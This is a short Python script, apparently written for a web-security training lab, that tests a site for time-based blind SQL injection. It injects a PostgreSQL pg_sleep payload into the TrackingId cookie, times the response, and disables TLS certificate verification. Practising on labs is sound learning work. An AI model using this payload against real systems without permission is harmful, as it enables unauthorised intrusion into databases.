
#!/usr/bin/env python3

import requests
import time
import urllib3

urllib3.disable_warnings(
    urllib3.exceptions.InsecureRequestWarning
)

# Configuración del laboratorio
url = "URL_DE_TU_LABORATORIO"
tracking_id = "TRACKING_ID"

DELAY = 1.5
THRESHOLD = 1.3

session = requests.Session()

def test_delay():

    payload = "' || (SELECT pg_sleep(1.5)) || '"

    cookies = {
        "TrackingId": tracking_id + payload
    }

    print("[+] Probando posible SQLi Time-based...")

    try:
        start = time.perf_counter()

        response = session.get(
            url,
            cookies=cookies,
            verify=False,
            timeout=10
        )

        elapsed = time.perf_counter() - start

        print(f"[+] Código HTTP: {response.status_code}")
        print(f"[+] Tiempo de respuesta: {elapsed:.2f} segundos")

        if elapsed >= THRESHOLD:
            print("[!] Retraso compatible con pg_sleep detectado.")
        else:
            print("[-] No se observó el retraso esperado.")

    except requests.RequestException as error:
        print(f"[!] Error: {error}")


if __name__ == "__main__":
    test_delay()
